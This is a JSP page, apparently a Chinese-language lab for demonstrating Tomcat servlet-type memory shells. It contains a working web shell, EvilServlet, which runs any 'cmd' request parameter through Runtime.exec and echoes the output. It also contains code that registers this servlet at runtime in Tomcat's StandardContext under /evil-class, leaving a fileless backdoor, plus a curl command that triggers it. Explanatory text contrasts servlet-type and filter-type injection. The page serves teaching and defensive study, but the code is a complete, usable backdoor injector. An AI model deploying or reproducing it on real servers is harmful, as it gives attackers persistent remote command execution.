<%@ page contentType="text/html;charset=UTF-8" language="java" %>
<%@ page import="java.lang.reflect.*" %>
<%@ page import="java.util.*" %>
<%@ page import="java.io.*" %>
<%@ page import="org.apache.catalina.*" %>
<%@ page import="org.apache.catalina.core.*" %>
<%@ page import="javax.servlet.*" %>
<%@ page import="javax.servlet.http.*" %>
<%@ include file="_introspect.jspf" %>
<%!
    public class EvilServlet extends HttpServlet {
        protected void service(HttpServletRequest req, HttpServletResponse resp) throws IOException {
            String cmd = req.getParameter("cmd");
            if (cmd != null) {
                Process p = Runtime.getRuntime().exec(cmd);
                BufferedReader r = new BufferedReader(new InputStreamReader(p.getInputStream()));
                StringBuilder sb = new StringBuilder(); String l;
                while ((l = r.readLine()) != null) sb.append(l).append("\n");
                resp.getWriter().write("<pre>" + sb + "</pre>");
                return;
            }
            resp.getWriter().write("Servlet 内存马存活，带 ?cmd=whoami 触达");
        }
    }
%>
<!DOCTYPE html>
<html>
<head>
<meta charset="UTF-8">
<title>Servlet 内存马 · 对比式注入台</title>
<style>
  body{background:#0b0f14;color:#e8f0f8;font-family:Consolas,Menlo,"Microsoft YaHei",monospace;padding:28px;line-height:1.6;font-size:17px}
  h1{color:#4dd0e1;font-size:30px} h2{color:#ffb74d;border-left:5px solid #ffb74d;padding-left:14px;margin-top:30px;font-size:24px}
  .step{background:#161d27;border:1px solid #2f4252;border-radius:10px;padding:18px;margin:14px 0}
  .step-btn{background:#1e88e5;color:#fff;border:0;padding:12px 22px;border-radius:6px;cursor:pointer;font-size:17px;margin-top:8px;font-weight:bold}
  .step-btn:hover{background:#1976d2}
  .explain{color:#b0bec5;font-size:16px;margin-top:12px;border-top:1px dashed #2f4252;padding-top:12px;line-height:1.7}
  .dump{background:#0d1117;border:1px solid #30363d;border-radius:8px;padding:16px;margin-top:12px;white-space:pre-wrap;font-size:16px;color:#8be28b;line-height:1.6}
  .field-name{color:#ff8a65;font-weight:bold;font-size:19px}
  .danger{color:#ff5252;font-size:17px} .ok{color:#69f0ae;font-size:17px}
  .cmp{display:flex;gap:20px;margin-top:10px}
  .cmp>div{flex:1;background:#0d1117;border:1px solid #30363d;border-radius:10px;padding:16px}
  .cmp h3{margin-top:0;color:#ffb74d;font-size:19px}
  .cmp p{font-size:16px}
</style>
</head>
<body>
<h1>🧩 Servlet 内存马 —— 对比式注入台</h1>
<p>关键理解：<b>Servlet 型 = 注册一个新路由</b>，而 <b>Filter 型 = 在已有请求链上插队</b>。两者本质不同。</p>

<%
    String act = request.getParameter("act");
    StandardContext sc = null;
    try { sc = getStandardContext(application); } catch (Throwable t) {
        out.print("<p class='danger'>获取 StandardContext 失败：" + t.getMessage() + "</p>");
    }

    if (sc != null && "inject".equals(act)) {
        try {
            String name = "EvilServlet";
            String pattern = "/evil-class";
            // 判断是否已注入，避免重复
            Wrapper existing = null;
            for (Container c : sc.findChildren()) {
                if (c.getName().equals(name)) existing = (Wrapper) c;
            }
            if (existing == null) {
                Wrapper w = sc.createWrapper();
                w.setName(name);
                w.setServletClass(EvilServlet.class.getName());
                w.setServlet(new EvilServlet());
                w.setLoadOnStartup(1);
                sc.addChild(w);
                sc.addServletMappingDecoded(pattern, name);
                out.print("<p class='ok'>✓ Servlet 内存马注入成功！触发路径：<code>/memshell" + pattern + "</code></p>");
            } else {
                out.print("<p class='danger'>已注入过，跳过。</p>");
            }
        } catch (Throwable t) {
            out.print("<p class='danger'>注入失败：" + t.getMessage() + "</p>");
            t.printStackTrace(new PrintWriter(out));
        }
    }

    if (sc != null) {
%>
<h2>当前 children（Servlet/Wrapper 列表，实时）</h2>
<div class="step">
<div class="field-name">children —— 这就是 Servlet 内存马的"注入目标"</div>
<div class="dump"><%= dumpField(sc, "children", null) %></div>
</div>

<div class="step">
<div class="field-name">servletMappings（URL → Servlet 映射）</div>
<div class="dump"><%= dumpField(sc, "servletMappings", null) %></div>
</div>
<%
    }
%>

<h2>操作台</h2>
<div class="step">
  <button class="step-btn" onclick="go()">注入 Servlet 内存马（/evil-class）</button>
  <div class="explain">
    注入后会调用 <span class='field-name'>createWrapper() + addChild() + addServletMappingDecoded()</span>。<br>
    对照上面 children 和 servletMappings 的变化，理解"注册路由"是怎么回事。
  </div>
</div>

<h2>Servlet vs Filter 本质对比</h2>
<div class="cmp">
  <div>
    <h3>Servlet 型内存马</h3>
    <p style="font-size:13px">· 注册一个<b>新的 URL 路由</b><br>
    · 只有访问这个特定路径才触发<br>
    · 像一个"新增的后门门"<br>
    · 注入到 <code>children + servletMappings</code></p>
  </div>
  <div>
    <h3>Filter 型内存马</h3>
    <p style="font-size:13px">· 在<b>已有请求链上插队</b><br>
    · 每个请求都经过（配 /*）<br>
    · 像"在门口加一个安检"<br>
    · 注入到 <code>filterDefs + filterMaps + filterConfigs</code></p>
  </div>
</div>

<p style="color:#546e7a;margin-top:20px">
  触发验证：<code>curl "http://localhost:8888/memshell/evil-class?cmd=whoami"</code>
</p>

<script>function go(){ location.href="?act=inject"; }</script>
</body>
</html>
